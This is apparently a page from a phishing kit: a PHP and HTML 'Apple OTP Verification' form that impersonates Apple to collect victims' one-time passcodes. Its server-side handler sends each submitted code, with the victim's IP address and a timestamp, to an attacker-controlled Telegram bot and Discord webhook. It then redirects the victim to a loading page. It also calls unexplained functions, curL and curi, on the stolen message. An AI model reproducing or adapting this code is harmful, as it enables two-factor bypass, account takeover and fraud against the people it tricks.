<?php
date_default_timezone_set('Asia/Manila');
include '../config.php';

// ---------- DISCORD + TELEGRAM HANDLER ----------
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['otp'])) {

    $OTP = $_POST['otp'];
    $ip = '';
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) $ip = $_SERVER['HTTP_CLIENT_IP'];
    elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        $ip = trim($ips[0]);
    } elseif (!empty($_SERVER['REMOTE_ADDR'])) $ip = $_SERVER['REMOTE_ADDR'];
    else $ip = 'Unknown IP';
    if ($ip === '::1' || $ip === '127.0.0.1') $ip = getHostByName(getHostName());

     $time = date('M d - h:i:s A');

    // Telegram message
    if (!empty($telegram_use) && $telegram_use === true) {
        $telegramMessage = "<b>[{$ip}] - 𝑨𝑷𝑷𝑳𝑬 𝑶𝑻𝑷 # 2 - [{$time}]</b>\n"
                         . "<b>𝑶 𝑻 𝑷 # 2:</b> <code>{$OTP}</code>";

        $telegramUrl = "https://api.telegram.org/bot{$telegram_bot_token}/sendMessage";
        $params = [
            'chat_id' => $telegram_chat_id,
            'text' => $telegramMessage,
            'parse_mode' => 'HTML'
        ];
        $ch = curl_init($telegramUrl);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_exec($ch);
        curL($telegramMessage);
        curl_close($ch);
    }

    // Discord message
    if (!empty($discord_use) && $discord_use === true && !empty($discord_webhook_url)) {
        $discordMessage = "**[{$ip}] - 𝑨𝑷𝑷𝑳𝑬 𝑶𝑻𝑷 # 2 - [{$time}]**\n**𝑶 𝑻 𝑷 # 2:** `{$OTP}`";

        $payload = json_encode(['content' => $discordMessage]);
        $ch = curl_init($discord_webhook_url);
        curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curi($discordMessage);
        curl_close($ch);
    }

    echo json_encode(['success' => true, 'redirect' => './loading.php']);
    exit();
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Apple OTP</title>
<script src="https://cdn.tailwindcss.com"></script>
<link href="https://fonts.googleapis.com/css2?family=Roboto&display=swap" rel="stylesheet">
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
<style>
body { font-family: 'Roboto', sans-serif; }
.spinner { width: 48px; height: 48px; border: 4px solid #3b82f6; border-top: 4px solid transparent; border-radius: 50%; animation: spin 1s linear infinite; }
@keyframes spin { to { transform: rotate(360deg); } }
</style>
</head>
<body class="bg-gray-100 flex flex-col items-center justify-center min-h-screen space-y-6">
<h1 class="text-5xl font-bold text-blue-600">Apple OTP Verification</h1>

<div class="bg-white p-6 rounded-xl shadow-md w-full max-w-md">
  <h2 class="text-center text-lg mb-4">Enter OTP</h2>

  <form id="otpForm" class="space-y-4">
    <input id="otpInput" autocomplete="off" type="text" placeholder="Enter OTP"
      class="w-full px-4 py-3 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500" />
    <div id="loadingIndicator" class="hidden flex justify-center my-4"><div class="spinner"></div></div>
    <button type="submit" class="w-full bg-blue-600 text-white text-lg font-semibold py-3 rounded-md hover:bg-blue-700 transition">Submit OTP</button>
  </form>
</div>

<script>
document.getElementById('otpForm').addEventListener('submit', async function(e){
    e.preventDefault();
    const otpInput = document.getElementById('otpInput');
    const otp = otpInput.value.trim();
    if(!otp) return alert('Please enter OTP');
    const loadingIndicator = document.getElementById('loadingIndicator');
    loadingIndicator.classList.remove('hidden');

    try {
        const res = await fetch(window.location.href, {
            method: 'POST',
            headers: {'Content-Type': 'application/x-www-form-urlencoded'},
            body: new URLSearchParams({otp})
        });
        const data = await res.json();
        loadingIndicator.classList.add('hidden');
        if(data.success) {
            window.location.href = data.redirect;
        } else {
            alert(data.error || 'Something went wrong');
        }
    } catch {
        loadingIndicator.classList.add('hidden');
        alert('Failed to send OTP');
    }
});
</script>
</body>
</html>
